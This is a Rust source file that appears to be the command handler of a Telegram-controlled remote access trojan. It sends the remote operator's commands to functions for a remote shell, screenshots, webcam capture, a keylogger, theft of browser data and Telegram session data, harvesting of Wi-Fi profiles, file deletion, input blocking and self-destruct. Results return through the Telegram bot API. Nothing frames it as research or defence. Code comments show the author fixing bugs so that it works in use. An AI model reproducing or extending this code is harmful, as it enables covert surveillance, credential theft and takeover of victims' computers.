use reqwest::blocking::Client;
use crate::telegram::api::{send_message, send_file};
use crate::sysinfo::get_system_info;
use crate::commands::{exec, sys, admin, stealer, fs, fun};

pub fn handle_command(client: &Client, text: &str) {
    let parts: Vec<&str> = text.splitn(2, ' ').collect();
    let cmd = parts[0];
    let args = if parts.len() > 1 { parts[1].trim() } else { "" };
    let clean_cmd = cmd.trim_start_matches(&['#', '/'][..]);

    match clean_cmd {
        "help" | "h" => {
            send_message(client, "<b>Commands:</b>\n\
            <code>#status</code> — sysinfo\n\
            <code>#cmd</code> &lt;cmd&gt; — shell\n\
            <code>#ps</code> — processes\n\
            <code>#kp</code> &lt;pid&gt; — kill PID\n\
            <code>#s</code> — screenshot\n\
            <code>#cam</code> — webcam\n\
            <code>#kl</code> — start keylogger\n\
            <code>#d</code> &lt;path&gt; — download\n\
            <code>#steal</code> — browser data\n\
            <code>#tg</code> — Telegram tdata\n\
            <code>#flip</code> — rotate screen\n\
            <code>#mouse</code> — swap buttons\n\
            <code>#desktop</code> — hide icons\n\
            <code>#wallpaper</code> &lt;path&gt;
<code>#wpu</code> &lt;url&gt; — wallpaper from URL
<code>#beep</code> &lt;freq&gt; &lt;ms&gt;
<code>#sound</code> &lt;path&gt;\n\
            <code>#block</code> &lt;secs&gt;\n\
            <code>#ls</code> &lt;path&gt; — list files\n\
            <code>#rm</code> &lt;path&gt; — delete\n\
            <code>#mv</code> &lt;src&gt;|&lt;dst&gt;\n\
            <code>#apps</code> — installed apps\n\
            <code>#wifi</code> — wifi profiles\n\
            <code>#sd</code> — shutdown\n\
            <code>#r</code> — reboot\n\
            <code>#k</code> — self-destruct");
        }
        "status" | "st"   => send_message(client, &get_system_info()),
        "cmd" | "c"        => exec::cmd(client, args),
        "exec" | "e"       => exec::exec(client, args),
        "msg" | "m"        => exec::msg(client, args),
        "ps" | "p"         => sys::ps(client),
        "killpid" | "kp"   => sys::killpid(client, args),
        "screenshot" | "s" => sys::screenshot(client),
        "download" | "d" | "dl" => sys::download(client, args),
        "wifi"             => sys::wifi(client),
        "ip"               => sys::ipinfo(client),
        // FIX: webcam wrapped in catch_unwind — panic doesn't kill process
        "webcam" | "cam" => {
            send_message(client, "<b>Webcam</b>\n<pre>capturing...</pre>");
            use std::panic::{catch_unwind, AssertUnwindSafe};
            match catch_unwind(AssertUnwindSafe(|| crate::features::webcam::take_photo())) {
                Ok(Some(path)) => { send_file(client, &path); let _ = std::fs::remove_file(path); }
                Ok(None) => send_message(client, "<b>Error</b>\n<pre>webcam not found</pre>"),
                Err(_) => send_message(client, "<b>Error</b>\n<pre>webcam panicked — driver issue</pre>"),
            }
        }
        // FIX: keylogger starts on command, not at startup
        "kl" => {
            let kl_client = reqwest::blocking::Client::new();
            crate::features::keylogger::start_keylogger(kl_client);
            send_message(client, "<b>Keylogger</b>\n<pre>started — logs every 60s</pre>");
        }
        "flip"             => fun::screen_flip(client),
        "mouse"            => fun::swap_mouse(client),
        "desktop"          => fun::hide_desktop(client),
                "wallpaper" | "wp" => fun::set_wallpaper(client, args),
        "wpu" => fun::set_wallpaper_url(client, args),
        "beep" => fun::beep(client, args),
        "sound" | "snd" => fun::play_sound(client, args),
        "block"            => fun::block_input(client, args),
        "shutdown" | "sd"  => admin::shutdown(client),
        "reboot" | "r"     => admin::reboot(client),
        "kill" | "k"       => admin::kill(client),
        "steal"            => stealer::steal(client),
        "tg" | "telegram"  => stealer::steal_telegram(client),
        "ls" | "dir"       => fs::list_dir(client, args),
        "rm" | "del"       => fs::remove(client, args),
        "mv" | "ren"       => fs::rename(client, args),
        "apps"             => sys::list_apps(client),
        "uninstall"        => sys::uninstall_app(client, args),
        other => {
            send_message(client, &format!("<b>Unknown:</b> <code>{}</code>\nType <code>#help</code>", other));
        }
    }
}
